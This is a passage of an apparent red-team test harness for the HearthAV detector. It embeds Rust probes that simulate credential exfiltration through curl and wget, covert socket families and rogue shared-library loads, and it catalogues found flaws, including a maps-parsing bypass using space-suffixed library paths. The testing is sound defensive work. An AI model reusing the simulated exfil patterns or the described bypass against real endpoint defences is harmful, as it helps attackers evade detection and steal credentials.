        eng.event(&mk_ev(1000, 6251, 62510, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0));
        eng.sample(&mk_ws(6251, 62510, 8802, dst_other_ip, 443, ts + SECOND));
        let mut trig_hold = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.mesh_egress_hold") && d.level == hearth_wall::Level::Sever {
                trig_hold = true;
            }
        }

        eng.event(&mk_ev(1000, 6252, 62520, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0));
        eng.event(&mk_ev(1000, 6252, 62520, hearth_abi::Kind::Connect, hearth_abi::Class::Tcp, ts + SECOND, [198, 51, 100, 77], 8443));
        let mut trig_num = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.watch_ioc") {
                trig_num = true;
            }
        }

        eng.event(&mk_ev(1000, 6253, 62530, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0));
        eng.event(&mk_ev(1000, 6253, 62530, hearth_abi::Kind::Connect, hearth_abi::Class::Tcp, ts + SECOND, [203, 0, 113, 99], 9443));
        let mut trig_str = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.watch_ioc") {
                trig_str = true;
            }
        }

        let num_key_match = wall.has_mesh_watch_ioc(__NUM_HASH__u64, ts + SECOND);
        let str_ep_match = wall.has_mesh_watch_ioc(hearth_wall::watch_ioc_key(IpAddr::V4(Ipv4Addr::new(203, 0, 113, 99)), 9443), ts + SECOND);
        println!(
            "L5R4_RUST:L5R4-1C-01:{{\"acc_scr\":{},\"acc_hold\":{},\"acc_num\":{},\"acc_str\":{},\"trig_scr\":{},\"trig_hold\":{},\"trig_num\":{},\"trig_str\":{},\"num_key_match\":{},\"str_ep_match\":{}}}",
            acc_scr, acc_hold, acc_num, acc_str, trig_scr, trig_hold, trig_num, trig_str, num_key_match, str_ep_match
        );
    }

    #[test]
    fn l5r4_1d_01_rust_uid_boundary_matrix() {
        let ts = 10 * hearth_abi::SECOND;
        let mut acc = 0u32;
        for uid in [60000u32, 60001, 60513, 61184, 65519, 65533] {
            let mut b = [0u8; 128];
            b[..8].copy_from_slice(&ts.to_le_bytes());
            b[8..16].copy_from_slice(&55u64.to_le_bytes());
            b[24..32].copy_from_slice(&4u64.to_le_bytes());
            b[32..40].copy_from_slice(&77u64.to_le_bytes());
            b[48..52].copy_from_slice(&88u32.to_le_bytes());
            b[56..60].copy_from_slice(&7u32.to_le_bytes());
            b[60] = hearth_abi::Kind::Exec as u8;
            b[64] = hearth_abi::Class::MemfdExec as u8;
            b[68..72].copy_from_slice(&uid.to_le_bytes());
            b[72..77].copy_from_slice(b"r4uid");
            let Ok(ex) = hearth_abi::Event::parse(&b) else { continue; };
            let mut w = hearth_wall::Engine::new(hearth_wall::Mode::Autonomous);
            w.event(&ex);
            let s = hearth_abi::WallSample {
                ts: ts + hearth_abi::SECOND, pid: 88, uid, start: 55, cgroup: 4, cookie: 992,
                lineage: 55 ^ (88u64 << 32), dev: 7, ino: 77, generation: 0,
                taint_flags: hearth_abi::MEMFD, zone_id: 0,
                remote: IpAddr::V4(Ipv4Addr::new(169, 254, 169, 254)),
                local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 5)),
                port: 80, local_port: 50222, protocol: 6, seq: 0, ingress: false, tcp_flags: 2,
                payload_len: 0, payload: Vec::new(),
            };
            w.sample(&s);
            let Some(dec) = w.pop() else { continue; };
            let plan = responses::Responses::default().plan(&dec, WallMode::Autonomous, ts + hearth_abi::SECOND, std::time::Duration::from_secs(10));
            if dec.level == hearth_wall::Level::Sever && plan.is_some_and(|p| p.action == WallAction::Deny && p.target.uid == uid) {
                acc += 1;
            }
        }
        let mut rej = 0u32;
        for uid in [0u32, 999, 65534, 65535] {
            let mut b = [0u8; 128];
            b[..8].copy_from_slice(&ts.to_le_bytes());
            b[8..16].copy_from_slice(&55u64.to_le_bytes());
            b[24..32].copy_from_slice(&4u64.to_le_bytes());
            b[32..40].copy_from_slice(&77u64.to_le_bytes());
            b[48..52].copy_from_slice(&88u32.to_le_bytes());
            b[56..60].copy_from_slice(&7u32.to_le_bytes());
            b[60] = hearth_abi::Kind::Exec as u8;
            b[64] = hearth_abi::Class::MemfdExec as u8;
            b[68..72].copy_from_slice(&uid.to_le_bytes());
            b[72..77].copy_from_slice(b"r4uid");
            if hearth_abi::Event::parse(&b).is_err() && !hearth_abi::is_user_uid(uid) {
                rej += 1;
            }
        }
        println!("L5R4_RUST:L5R4-1D-01:{{\"rust_acc\":{},\"rust_rej\":{}}}", acc, rej);
    }
}
'''
    return (
        tpl.replace("__F_SCR__", json.dumps(wire_frames.get("scrutiny", "")))
        .replace("__F_HOLD__", json.dumps(wire_frames.get("hold", "")))
        .replace("__F_NUM__", json.dumps(wire_frames.get("watch_ioc_num", "")))
        .replace("__F_STR__", json.dumps(wire_frames.get("watch_ioc_str", "")))
        .replace("__NUM_HASH__", str(num_peer_hash))
    )


RUST_WALL_R4_PROBES = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r4_wall_probes {
    use super::*;
    use hearth_abi::{Class, Kind, INTERPRETER, SECOND, WALL_USER_IMAGE};
    use std::net::{IpAddr, Ipv4Addr};

    fn mk_ev(uid: u32, pid: u32, start: u64, kind: Kind, class: Class, ts: u64, dst: [u8; 4], port: u16, fam: u8, proto: u8) -> Event {
        let mut b = [0u8; 128];
        b[..8].copy_from_slice(&ts.to_le_bytes());
        b[8..16].copy_from_slice(&start.to_le_bytes());
        b[24..32].copy_from_slice(&4u64.to_le_bytes());
        b[32..40].copy_from_slice(&(700u64 + pid as u64).to_le_bytes());
        b[48..52].copy_from_slice(&pid.to_le_bytes());
        b[56..60].copy_from_slice(&7u32.to_le_bytes());
        b[60] = kind as u8;
        b[64] = class as u8;
        b[68..72].copy_from_slice(&uid.to_le_bytes());
        b[72..78].copy_from_slice(b"r4wall");
        if matches!(kind, Kind::Connect | Kind::Sendmsg) {
            if fam == 2 {
                b[104..108].copy_from_slice(&dst);
                b[120..122].copy_from_slice(&port.to_le_bytes());
            }
            b[122] = fam;
            b[123] = proto;
        }
        Event::parse(&b).expect("valid r4 wall event")
    }

    fn mk_s(uid: u32, pid: u32, start: u64, cookie: u64, ts: u64, dst: Ipv4Addr, port: u16, len: u32, ingress: bool, taints: u32) -> WallSample {
        WallSample {
            ts, pid, uid, start, cgroup: 4, cookie, lineage: start ^ (u64::from(pid) << 32),
            dev: 7, ino: 700u64 + pid as u64, generation: 0, taint_flags: taints, zone_id: 0,
            remote: IpAddr::V4(dst), local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 5)),
            port, local_port: 52001, protocol: 6, seq: 0, ingress, tcp_flags: 0x18,
            payload_len: len, payload: Vec::new(),
        }
    }

    fn max_lvl(w: &mut Engine) -> Option<Level> {
        let mut best: Option<Level> = None;
        while let Some(d) = w.pop() {
            best = Some(best.map_or(d.level, |c| c.max(d.level)));
        }
        best
    }

    #[test]
    fn l5r4_1c_03_04_rc15_cred_exfil_and_benign_twins() {
        let ts0 = 20 * SECOND;
        let dst = Ipv4Addr::new(198, 51, 100, 91);
        let run_up = |path: &str, read_cred: bool, chunks: u64| -> String {
            let mut w = Engine::new(Mode::Autonomous);
            let ex = mk_ev(1000, 410, 4100, Kind::Exec, Class::Other, ts0, [0; 4], 0, 0, 0);
            w.exec_provenance(&ex, path);
            w.event(&ex);
            let cls = if read_cred { Class::Credential } else { Class::Other };
            w.event(&mk_ev(1000, 410, 4100, Kind::Open, cls, ts0 + 1, [0; 4], 0, 0, 0));
            let mut best: Option<Level> = None;
            for k in 0..chunks {
                w.sample(&mk_s(1000, 410, 4100, 9101, ts0 + 10_000 + k * 1_000_000, dst, 443, 64 * 1024, false, 0));
                if let Some(l) = max_lvl(&mut w) {
                    best = Some(best.map_or(l, |c| c.max(l)));
                }
            }
            format!("{:?}", best)
        };
        let curl_2m = run_up("/usr/bin/curl", true, 32);
        let curl_8m = run_up("/usr/bin/curl", true, 128);
        let wget_2m = run_up("/usr/bin/wget", true, 32);
        let wget_8m = run_up("/usr/bin/wget", true, 128);
        let b_curl_3m = run_up("/usr/bin/curl", false, 48);
        let b_wget_3m = run_up("/usr/bin/wget", false, 48);
        let b_rsync = run_up("/usr/bin/rsync", true, 64);

        println!(
            "L5R4_RUST:L5R4-1C-03:{{\"curl_2m\":{:?},\"curl_8m\":{:?},\"wget_2m\":{:?},\"wget_8m\":{:?}}}",
            curl_2m, curl_8m, wget_2m, wget_8m
        );
        println!(
            "L5R4_RUST:L5R4-1C-04:{{\"b_curl_3m\":{:?},\"b_wget_3m\":{:?},\"b_rsync\":{:?}}}",
            b_curl_3m, b_wget_3m, b_rsync
        );
    }

    #[test]
    fn l5r4_1d_02_03_uid_storm_and_covert_af() {
        let ts0 = 40 * SECOND;
        let dst = Ipv4Addr::new(198, 51, 100, 204);
        let run_storm = |num_lin: u64, per_lin: u64| -> (bool, String, String, String, Vec<String>) {
            let mut w = Engine::new(Mode::Autonomous);
            for k in 0..per_lin {
                for lin in 1..=num_lin {
                    w.flood.observe(1000, 0x8000 + lin, ts0 + (k * num_lin + lin) * 100);
                }
            }
            w.telemetry_flood_attributed(1000, 0, ts0 + SECOND);
            let loss = w.loss;

            // Attacker 1: unverified /tmp/r4_storm_exfil
            w.event(&mk_ev(1000, 511, 5110, Kind::Exec, Class::Other, ts0 + 2 * SECOND, [0; 4], 0, 0, 0));
            w.sample(&mk_s(1000, 511, 5110, 9611, ts0 + 2 * SECOND + 5000, dst, 443, 1024, false, WALL_USER_IMAGE));
            let atk_unver = format!("{:?}", max_lvl(&mut w));

            // Attacker 2: verified /usr/bin/python3 interpreter
            let ex_py = mk_ev(1000, 512, 5120, Kind::Exec, Class::Interpreter, ts0 + 2 * SECOND, [0; 4], 0, 0, 0);
            w.exec_provenance(&ex_py, "/usr/bin/python3");
            w.event(&ex_py);
            w.sample(&mk_s(1000, 512, 5120, 9612, ts0 + 2 * SECOND + 6000, dst, 443, 1024, false, INTERPRETER));
            let atk_py = format!("{:?}", max_lvl(&mut w));

            // Attacker 3: verified /usr/bin/curl that read a credential
            let ex_c = mk_ev(1000, 513, 5130, Kind::Exec, Class::Other, ts0 + 2 * SECOND, [0; 4], 0, 0, 0);
            w.exec_provenance(&ex_c, "/usr/bin/curl");
            w.event(&ex_c);
            w.event(&mk_ev(1000, 513, 5130, Kind::Open, Class::Credential, ts0 + 2 * SECOND + 100, [0; 4], 0, 0, 0));
            w.sample(&mk_s(1000, 513, 5130, 9613, ts0 + 2 * SECOND + 7000, dst, 443, 1024, false, 0));
            let atk_curl = format!("{:?}", max_lvl(&mut w));

            // 6 Unseen Benign Twins: rsync, borg, thunderbird, git, firefox, ssh
            let apps = [
                (611u32, "/usr/bin/rsync", 9711u64),
                (612, "/usr/bin/borg", 9712),
                (613, "/usr/bin/thunderbird", 9713),
                (614, "/usr/bin/git", 9714),
                (615, "/usr/lib/firefox/firefox", 9715),
                (616, "/usr/bin/ssh", 9716),
            ];
            let mut bres = Vec::new();
            for (pid, path, cookie) in apps {
                let st = 9000 + pid as u64;
                let bx = mk_ev(1000, pid, st, Kind::Exec, Class::Other, ts0 + 3 * SECOND, [0; 4], 0, 0, 0);
                w.exec_provenance(&bx, path);
                w.event(&bx);
                w.sample(&mk_s(1000, pid, st, cookie, ts0 + 3 * SECOND + 10_000, dst, 443, 1024, false, 0));
                bres.push(format!("{:?}", max_lvl(&mut w)));
            }
            (loss, atk_unver, atk_py, atk_curl, bres)
        };

        let s10 = run_storm(10, 12);
        let s80 = run_storm(80, 4);

        // Covert AF_PACKET(17), AF_VSOCK(40), AF_XDP(44) proto==0
        let mut covert_hits = 0u32;
        let mut wc = Engine::new(Mode::Autonomous);
        wc.event(&mk_ev(1000, 711, 7110, Kind::Exec, Class::Other, ts0, [0; 4], 0, 0, 0));
        for (idx, fam) in [17u8, 40u8, 44u8].into_iter().enumerate() {
            let ev = mk_ev(1000, 711, 7110, Kind::Connect, Class::Udp, ts0 + (idx as u64 + 1) * 61 * SECOND, [0; 4], 0, fam, 0);
            wc.event(&ev);
            while let Some(d) = wc.pop() {
                if d.factors.contains(&"wall.covert_protocol") {
                    covert_hits += 1;
                    break;
                }
            }
        }

        println!(
            "L5R4_RUST:L5R4-1D-02:{{\"loss_10\":{},\"loss_80\":{},\"unver_10\":{:?},\"py_10\":{:?},\"curl_10\":{:?},\"unver_80\":{:?},\"py_80\":{:?},\"curl_80\":{:?},\"covert_hits\":{}}}",
            s10.0, s80.0, s10.1, s10.2, s10.3, s80.1, s80.2, s80.3, covert_hits
        );
        println!(
            "L5R4_RUST:L5R4-1D-03:{{\"b10\":{:?},\"b80\":{:?}}}",
            s10.4, s80.4
        );
    }
}
'''

RUST_MIRAGE_R4_PROBES = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r4_mirage_probes {
    use super::*;
    use std::net::{IpAddr, Ipv6Addr};

    #[test]
    fn l5r4_1a_04_mirage_rc02_regression() {
        let eng = MirageEngine::new(SipKey::new(0x2233_4455_6677_8899, 0x9988_7766_5544_3322), PowerProfile::AcPower);
        let mut ok = true;
        for p in 0..6u16 {
            let src = IpAddr::V6(Ipv6Addr::new(0x2001, 0x0db8, 0, 0, 0, 0, 0, 0x40 + p));
            let dst = IpAddr::V6(Ipv6Addr::new(0x2001, 0x0db8, 0, 0, 0, 0, 0, 4));
            let r = eng.build_synack(src, dst, 43000 + p, 443, 94, 120 * hearth_abi::SECOND).expect("reply");
            if r.window != r.persona.init_window || r.window == 16 {
                ok = false;
            }
        }
        println!("L5R4_RUST:L5R4-1A-04-MIRAGE:{{\"rc02_ok\":{}}}", ok);
    }
}
'''


def run_docker_rust_probes(
    kvm_1a_maps: dict[str, Any],
    kvm_1c_wire: dict[str, Any],
) -> tuple[dict[str, dict[str, Any]], bool]:
    uid = os.getuid()
    gid = os.getgid()
    cargo_src = Path.home() / ".cargo"

    defenses_snip = _build_defenses_r4_snippet(kvm_1a_maps)
    hearthd_wall_snip = _build_hearthd_wall_r4_snippet(
        kvm_1c_wire["frames"], int(kvm_1c_wire["num_peer_hash"])
    )

    with tempfile.TemporaryDirectory(prefix="l5r4_rust_snips_") as td:
        td_path = Path(td)
        (td_path / "wall_r4.rs").write_text(RUST_WALL_R4_PROBES, encoding="utf-8")
        (td_path / "mirage_r4.rs").write_text(RUST_MIRAGE_R4_PROBES, encoding="utf-8")
        (td_path / "defenses_r4.rs").write_text(defenses_snip, encoding="utf-8")
        (td_path / "hearthd_wall_r4.rs").write_text(hearthd_wall_snip, encoding="utf-8")

        script = (
            "set -e; "
            "rm -rf /tmp/l5r4_work && mkdir -p /tmp/l5r4_work; "
            "ln -s /repo/HearthAV/confinement /tmp/l5r4_work/confinement; "
            "cp -a /repo/HearthAV/core /tmp/l5r4_work/core; "
            "cat /snippets/wall_r4.rs >> /tmp/l5r4_work/core/crates/hearth-wall/src/lib.rs; "
            "cat /snippets/mirage_r4.rs >> /tmp/l5r4_work/core/crates/hearth-wall/src/inbound/mirage.rs; "
            "cat /snippets/defenses_r4.rs >> /tmp/l5r4_work/core/bins/hearthd/src/defenses.rs; "
            "cat /snippets/hearthd_wall_r4.rs >> /tmp/l5r4_work/core/bins/hearthd/src/wall.rs; "
            "cd /tmp/l5r4_work/core; "
            "cargo test --offline --locked -p hearth-wall --lib behavior::tests::asymmetric_egress_requires_multiple_samples_and_excludes_backups; "
            "cargo test --offline --locked -p hearth-wall --lib l5r4_ -- --nocapture; "
            "cargo test --offline --locked -p hearthd --features live --bin hearthd l5r4_ -- --nocapture"
        )
        cmd = [
            "docker", "run", "--rm", "--network", "none",
            "-u", f"{uid}:{gid}",
            "-v", f"{REPO_ROOT}:/repo:ro",
            "-v", f"{td_path}:/snippets:ro",
            "-v", f"{cargo_src}:/opt/cargo_ro:ro",
            "-e", "CARGO_HOME=/opt/cargo_ro",
            "-e", "CARGO_TARGET_DIR=/tmp/target",
            "hearthav-lab:phase3",
            "sh", "-c", script,
        ]
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=420)
        if proc.returncode != 0:
            raise RuntimeError(f"Docker Rust Law 5 R4 failed (rc={proc.returncode}):\n{proc.stdout[-2500:]}\n{proc.stderr[-2500:]}")

    parsed: dict[str, dict[str, Any]] = {}
    for line in proc.stdout.splitlines():
        if line.startswith("L5R4_RUST:"):
            _, pid, payload_json = line.split(":", 2)
            parsed[pid] = json.loads(payload_json)
    backup_test_ok = "behavior::tests::asymmetric_egress_requires_multiple_samples_and_excludes_backups ... ok" in proc.stdout
    return parsed, backup_test_ok


# ---------------------------------------------------------------------------
# New Root Cause Registry (Populated Exclusively from Empirically Broken Probes)
# ---------------------------------------------------------------------------
def build_new_root_causes(results: dict[str, dict[str, Any]]) -> list[dict[str, Any]]:
    broken_ids = {r["root_cause_id"] for r in results.values() if (not r["defended"]) and r.get("root_cause_id")}
    catalog = [
        {
            "id": "RC-23",
            "severity": "MEDIUM",
            "workstream": "1C",
            "keeps_open": "RC-22",
            "title": "hearth_mesh.send_wall_cue_ipc() STILL returns True on real hearthd request_verified() peer rejection (ECONNRESET swallowed by `except OSError: pass`) and on select() timeout",
            "location": "HearthAV/src/monitoring/hearth_mesh.py:1756-1765; HearthAV/core/crates/hearth-ipc/src/lib.rs:164-170",
            "exploit_poc": results.get("L5R4-1C-02", {}).get("evidence", ""),
            "fix_guidance": (
                "In `HearthAV/src/monitoring/hearth_mesh.py:1756-1765`, remove the inner `try: ... except OSError: pass` "
                "that swallows `ConnectionResetError` (`ECONNRESET`, raised by Linux when `hearthd`'s `request_verified()` "
                "drops a rejected peer's fd without calling `recv()` while the client's frame sits in the receive buffer) "
                "and fail closed when `select.select([client], [], [], 0.2)[0]` is empty: "
                "`if not select.select([client], [], [], 0.2)[0]: return False; reply = client.recv(64); return reply.strip() == b'ok'` "
                "(relying on the outer `except OSError: return False`)."
            ),
        },
        {
            "id": "RC-24",
            "severity": "HIGH",
            "workstream": "1A",
            "keeps_open": "RC-20",
            "title": "maps_has_untrusted_exec_for() truncates /proc/<pid>/maps pathnames at the first whitespace token, allowing 0o666 rogue/nested desktop libs ('libhi_core.so evil.so', 'libhi_core.so /evil.so') to bypass DESKTOP_NATIVE_LIBS and symlink_metadata checks",
            "location": "HearthAV/core/bins/hearthd/src/defenses.rs:307-372",
            "exploit_poc": results.get("L5R4-1A-03", {}).get("evidence", ""),
            "fix_guidance": (
                "In `HearthAV/core/bins/hearthd/src/defenses.rs:325-372` (`maps_has_untrusted_exec_for`), do NOT parse the "
                "`/proc/<pid>/maps` pathname with a single `line.split_whitespace().next()` token (which silently drops "
                "trailing space-separated segments like `evil.so` or `/evil.so` and stats the wrong legitimate `libhi_core.so`). "
                "Instead, extract the full remainder of the line after the 5th column (`inode`, trimmed of leading spaces/tabs) "
                "— or reject any `r-xp` line where `fields.next().is_some()` — AND verify `m.ino() == map_inode && m.nlink() == 1` "
                "inside `is_allowed_desktop_native_lib(..., check_fs=true)` so only the exact mapped inode is trusted."
            ),
        },
    ]
    return [rc for rc in catalog if rc["id"] in broken_ids]


def main() -> int:
    ap = argparse.ArgumentParser(description="Quiet Shield v1 Independent Red-Team Suite — Law 5 Round 4 (Law5-R4)")
    ap.add_argument("--kvm-worker", action="store_true", help="Internal mode: execute KVM-side probes and emit JSON")
    ap.add_argument("--output", default=str(DEFAULT_REPORT_PATH), help="Output JSON report path")
    args = ap.parse_args()

    if args.kvm_worker:
        res = run_kvm_worker()
        print("L5R4_KVM_JSON:" + json.dumps(res, sort_keys=True))
        return 0

    probes = build_probe_catalog()
    overlap, prior_checked = verify_zero_sha256_overlap_318(probes)
    print(f"[Law5-R4] Catalog built: {len(probes)} probes | SHA-256 overlap with {prior_checked} prior items (240+32+26+20): {overlap}")

    print("[Law5-R4] Running Modality 1: Host Python (RC-16 UID matrix & repo sweep, RC-11, RC-03, RC-10)...")
    py_shared = run_host_python_probes()

    print("[Law5-R4] Running Modality 2: Host C11 harnesses (real 3-arg sensor.bpf.c, self.bpf.c)...")
    c11_shared = run_host_c11_probes()

    print("[Law5-R4] Running Modality 3: Air-gapped Linux 6.8 KVM worker via vm_runner.py...")
    kvm_cmd = [
        sys.executable,
        str(HEARTH_ROOT / "tests/vm/hearthshell_vm_lab/vm_runner.py"),
        "exec",
        "--timeout", "120",
        "--cmd", "python3 -B /workspace/research/quiet_shield_v1/redteam/run_rt_law5_r4.py --kvm-worker",
    ]
    kvm_proc = subprocess.run(kvm_cmd, cwd=REPO_ROOT, capture_output=True, text=True, timeout=180)
    kvm_line = next((ln for ln in kvm_proc.stdout.splitlines() if ln.startswith("L5R4_KVM_JSON:")), None)
    if kvm_proc.returncode != 0 or kvm_line is None:
        raise RuntimeError(f"KVM Law5-R4 worker failed (rc={kvm_proc.returncode}):\n{kvm_proc.stdout[-2000:]}\n{kvm_proc.stderr[-2000:]}")
    kvm_res = json.loads(kvm_line.split("L5R4_KVM_JSON:", 1)[1])
    kvm_1a_maps = kvm_res.pop("_kvm_1a_maps")
    kvm_1c_wire = kvm_res.pop("_kvm_1c_wire")

    print("[Law5-R4] Running Modality 4: Offline Docker Rust probes (hearthav-lab:phase3, /repo:ro, --network none)...")
    rust_parsed, backup_test_ok = run_docker_rust_probes(kvm_1a_maps, kvm_1c_wire)

    all_results: dict[str, dict[str, Any]] = {}
    all_results.update(kvm_res)

    # Combine Host Python 3-manifest parity into L5R4-1E-03
    e03 = all_results["L5R4-1E-03"]
    e03_ok = bool(e03["passed"]) and bool(py_shared["rc10_manifests_ok"])
    all_results["L5R4-1E-03"] = {
        "defended": e03_ok,
        "passed": e03_ok,
        "root_cause_id": None if e03_ok else "RC-10",
        "evidence": f"{e03['evidence']}, all_3_manifests_byte_match={py_shared['rc10_manifests_ok']}.",
    }

    # Assemble Workstream 1A
    r1a01 = rust_parsed["L5R4-1A-01"]
    pass_1a01 = bool(kvm_1a_maps["loaded_all_4"]) and bool(r1a01["all_4_benign_accepted"])
    all_results["L5R4-1A-01"] = {
        "defended": pass_1a01,
        "passed": pass_1a01,
        "root_cause_id": None if pass_1a01 else "RC-20",
        "evidence": (
            f"KVM real ctypes.CDLL loaded all 4 desktop native libs={kvm_1a_maps['loaded_all_4']} "
            f"(captured {len(kvm_1a_maps['benign_4_lines'])} r-xp lines); compiled Rust "
            f"maps_has_untrusted_exec_for(&maps, Some((desktop_dir, uid, true))) accepted all 4 0o644 regular UID-owned libs={r1a01['all_4_benign_accepted']}."
        ),
    }

    r1a02 = rust_parsed["L5R4-1A-02"]
    def_1a02 = all(r1a02.values())
    all_results["L5R4-1A-02"] = {
        "defended": def_1a02,
        "passed": def_1a02,
        "root_cause_id": None if def_1a02 else "RC-20",
        "evidence": (
            f"Compiled Rust maps_has_untrusted_exec_for 7/7 direct adversarial checks: "
            f"0o666={r1a02['rej_0666']}, 0o664={r1a02['rej_0664']}, symlink={r1a02['rej_symlink']}, "
            f"evil.so={r1a02['rej_evil']}, sub/libhi_core.so={r1a02['rej_nested']}, "
            f"deleted={r1a02['rej_deleted']}, native_mode_None={r1a02['rej_native_none']}."
        ),
    }

    r1a03 = rust_parsed["L5R4-1A-03"]
    def_1a03 = bool(r1a03["rej_rogue_space"]) and bool(r1a03["rej_rogue_nested"])
    all_results["L5R4-1A-03"] = {
        "defended": def_1a03,
        "passed": def_1a03,
        "root_cause_id": None if def_1a03 else "RC-24",
        "evidence": (
            f"KVM real /proc/self/maps captured space-suffixed 0o666 rogue libs: "
            f"space_line={kvm_1a_maps['rogue_space_lines'][:1]}, nested_line={kvm_1a_maps['rogue_nested_lines'][:1]}; "
            f"compiled Rust hearthd::defenses::maps_has_untrusted_exec_for(&maps, Some((desktop_dir, uid, true))) "
            f"rejected 'libhi_core.so evil.so'={r1a03['rej_rogue_space']}, rejected 'libhi_core.so /evil.so'={r1a03['rej_rogue_nested']} "
            f"(defenses.rs:333-344 split_whitespace().next() truncates path at first space and stats legitimate libhi_core.so!)."
        ),
    }

    r1a04 = rust_parsed["L5R4-1A-04"]
    r_mir = rust_parsed["L5R4-1A-04-MIRAGE"]
    rc12_ok = r1a04["env_over_none"] and r1a04["env_vars_rej"] and r1a04["tracer_rej"] and r1a04["sym_chain_ok"]
    def_1a04 = rc12_ok and r1a04["rc01_ok"] and r_mir["rc02_ok"] and py_shared["rc03_ok"] and py_shared["rc11_ok"]
    all_results["L5R4-1A-04"] = {
        "defended": def_1a04,
        "passed": def_1a04,
        "root_cause_id": None if def_1a04 else "RC-12",
        "evidence": (
            f"RC-12 regressions: >64KiB env fail-closed={r1a04['env_over_none']}, GCONV/TUNABLES/LD_PRELOAD rej={r1a04['env_vars_rej']}, "
            f"TracerPid rej={r1a04['tracer_rej']}, 5-component symlink walk={r1a04['sym_chain_ok']}; "
            f"1A regressions: RC-01={r1a04['rc01_ok']}, RC-02={r_mir['rc02_ok']}, RC-03={py_shared['rc03_ok']}, RC-11={py_shared['rc11_ok']}."
        ),
    }

    # Assemble Workstream 1C
    r1c01 = rust_parsed["L5R4-1C-01"]
    all_4_ok = all(kvm_1c_wire["ok_results"].values()) and len(kvm_1c_wire["frames"]) == 4
    rust_4_acc = r1c01["acc_scr"] and r1c01["acc_hold"] and r1c01["acc_num"] and r1c01["acc_str"]
    rust_4_trig = r1c01["trig_scr"] and r1c01["trig_hold"] and r1c01["trig_num"] and r1c01["trig_str"] and r1c01["num_key_match"] and r1c01["str_ep_match"]
    def_1c01 = (
        all_4_ok
        and kvm_1c_wire["eof_false"]
        and kvm_1c_wire["rejected_false"]
        and kvm_1c_wire["malformed_err_false"]
        and rust_4_acc
        and rust_4_trig
    )
    all_results["L5R4-1C-01"] = {
        "defended": def_1c01,
        "passed": def_1c01,
        "root_cause_id": None if def_1c01 else "RC-22",
        "evidence": (
            f"KVM SEQPACKET wire & reply matrix: 4/4 b'ok'->True ({kvm_1c_wire['ok_results']}), "
            f"post-recv EOF b''->False ({kvm_1c_wire['eof_false']}), b'rejected'->False ({kvm_1c_wire['rejected_false']}), "
            f"malformed b'err'->False ({kvm_1c_wire['malformed_err_false']}); compiled Rust Wall::apply_mesh_cue(): "
            f"4/4 accepted={rust_4_acc}, live triggers(scr={r1c01['trig_scr']}, hold={r1c01['trig_hold']}, "
            f"num={r1c01['trig_num']}, str_203.0.113.99:9443={r1c01['trig_str']})."
        ),
    }

    r1c02 = rust_parsed["L5R4-1C-02"]
    kvm_rst_false = (kvm_1c_wire["kvm_close_without_recv_returned"] is False)
    kvm_stl_false = (kvm_1c_wire["kvm_stall_timeout_returned"] is False)
    rust_reqver_false = bool(r1c02["rejected_by_rust"]) and bool(r1c02["py_returned_false"]) and (not bool(r1c02["py_returned_true"]))
    def_1c02 = kvm_rst_false and rust_reqver_false and kvm_stl_false
    all_results["L5R4-1C-02"] = {
        "defended": def_1c02,
        "passed": def_1c02,
        "root_cause_id": None if def_1c02 else "RC-23",
        "evidence": (
            f"Real hearthd peer-verification rejection (close fd without recv -> ECONNRESET) + stalled timeout: "
            f"KVM close-without-recv returned {kvm_1c_wire['kvm_close_without_recv_returned']} (expected False); "
            f"LIVE compiled Rust hearth_ipc::Listener::request_verified(|| Some(uid), is_verified_alerts_peer) "
            f"rejected_by_rust={r1c02['rejected_by_rust']} -> live Python hearth_mesh.send_wall_cue_ipc() returned "
            f"{'True' if r1c02['py_returned_true'] else ('False' if r1c02['py_returned_false'] else 'OTHER')} (expected False!); "
            f"KVM stalled 50ms timeout returned {kvm_1c_wire['kvm_stall_timeout_returned']} (expected False; "
            f"hearth_mesh.py:1762 `except OSError: pass` swallows ConnectionResetError and falls through to `return True`!)."
        ),
    }

    r1c03 = rust_parsed["L5R4-1C-03"]
    def_1c03 = all("Sever" in r1c03[k] for k in ("curl_2m", "curl_8m", "wget_2m", "wget_8m")) and backup_test_ok
    all_results["L5R4-1C-03"] = {
        "defended": def_1c03,
        "passed": def_1c03,
        "root_cause_id": None if def_1c03 else "RC-15",
        "evidence": (
            f"Compiled hearth-wall Autonomous cred exfil: curl(2MiB)={r1c03['curl_2m']}, curl(8MiB)={r1c03['curl_8m']}, "
            f"wget(2MiB)={r1c03['wget_2m']}, wget(8MiB)={r1c03['wget_8m']}; upstream backup test={backup_test_ok}."
        ),
    }

    r1c04 = rust_parsed["L5R4-1C-04"]
    pass_1c04 = (r1c04["b_curl_3m"] == "None") and (r1c04["b_wget_3m"] == "None") and (r1c04["b_rsync"] == "None")
    all_results["L5R4-1C-04"] = {
        "defended": pass_1c04,
        "passed": pass_1c04,
        "root_cause_id": None if pass_1c04 else "RC-15",
        "evidence": f"Compiled hearth-wall benign twins: curl(3MiB Class::Other)={r1c04['b_curl_3m']}, wget(3MiB Class::Other)={r1c04['b_wget_3m']}, rsync(4MiB cred backup)={r1c04['b_rsync']} (0 FP).",
    }

    # Assemble Workstream 1D
    r1d01 = rust_parsed["L5R4-1D-01"]
    rc16 = py_shared["rc16"]
    def_1d01 = (
        all(rc16["inst_acc"]) and all(rc16["inst_rej"])
        and all(rc16["guard_acc"]) and all(rc16["guard_rej"])
        and r1d01["rust_acc"] == 6 and r1d01["rust_rej"] == 4
        and rc16["shell_496_ok"] and len(rc16["residual_hits"]) == 0
    )
    all_results["L5R4-1D-01"] = {
        "defended": def_1d01,
        "passed": def_1d01,
        "root_cause_id": None if def_1d01 else "RC-16",
        "evidence": (
            f"Boundary UIDs [60000..65533] vs [0,999,65534,65535]: installer.account()={sum(rc16['inst_acc'])}/6 & {sum(rc16['inst_rej'])}/4; "
